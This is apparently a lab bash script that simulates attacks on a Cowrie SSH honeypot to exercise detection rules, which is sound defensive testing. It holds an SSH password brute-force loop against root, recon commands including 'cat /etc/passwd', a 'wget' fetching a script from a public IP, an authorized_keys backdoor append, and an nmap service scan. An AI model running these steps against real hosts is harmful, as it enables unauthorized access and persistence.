#!/usr/bin/env bash
# Repeatable, non-destructive attacks against the Cowrie honeypot (rules 100110-100113 and 100400).
#   attack.sh [bruteforce|session|nmap|all] [target]      target defaults to 10.20.20.10
# Needs: sshpass, nmap, curl. Every step prints a UTC timestamp so it can be lined up with alerts.
# Cowrie only ever EMULATES a shell: nothing here runs on a real machine except the nmap probes.
set -euo pipefail
WHAT=${1:-all}; T=${2:-10.20.20.10}
PORT=${COWRIE_PORT:-22}
# Any PUBLIC IP that answers HTTP works: Cowrie refuses private ranges, and a bare IP is what rule 7 looks for
PUBLIC_IPS=${PUBLIC_IPS:-"1.1.1.1 9.9.9.9 208.67.222.222"}
ts() { date -u +%FT%TZ; }
say() { echo "$(ts) $*"; }
SSH=(ssh -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null -o LogLevel=ERROR -o ConnectTimeout=10 -o PubkeyAuthentication=no -p "$PORT")
login() { SSHPASS=$2 sshpass -e "${SSH[@]}" -tt "$1@$T" "${@:3}" || true; }   # stdin = what the "attacker" types

bruteforce() { # short wordlist; the 7th guess is in Cowrie's userdb.txt, so it ends in a success (rules 100110, 100111)
  say "bruteforce: root@$T:$PORT, wordlist of 6 wrong + 1 right"
  local pw
  for pw in 123456 password toor letmein qwerty 111111 admin123; do
    say "  try root:$pw"; login root "$pw" </dev/null >/dev/null 2>&1
  done
  say "bruteforce: done (last guess is expected to succeed)"
}

session() { # recon, a bare-IP download (rules 100112, 100400), an authorized_keys append (rule 100113)
  local ip code pick=
  for ip in $PUBLIC_IPS; do
    code=$(curl -s -m 5 -o /dev/null -w '%{http_code}' "http://$ip/test.sh" || true)
    say "  probe http://$ip/test.sh -> $code"
    [ "$code" != 000 ] && { pick=$ip; break; }
  done
  [ -n "$pick" ] || { say "session: no public IP answered HTTP from here"; exit 1; }
  say "session: root@$T:$PORT, recon + wget http://$pick/test.sh + authorized_keys append"
  printf '%s\n' 'uname -a' 'id' 'cat /etc/passwd' 'ps aux' "wget http://$pick/test.sh" \
    'mkdir -p ~/.ssh' 'echo "ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAABAQDacdlab acd-lab-attack" >> ~/.ssh/authorized_keys' exit \
    | login root admin123 >/dev/null 2>&1
  say "session: done"
}

scan() { say "nmap: service scan of $T"; nmap -sV -Pn -T4 --host-timeout 120s -p 22,80,443,2222,22222 "$T" | sed "s/^/  /"; say "nmap: done"; }

case $WHAT in
  bruteforce) bruteforce;; session) session;; nmap) scan;;
  all) bruteforce; session; scan;;
  *) echo "usage: $0 [bruteforce|session|nmap|all] [target]"; exit 2;;
esac
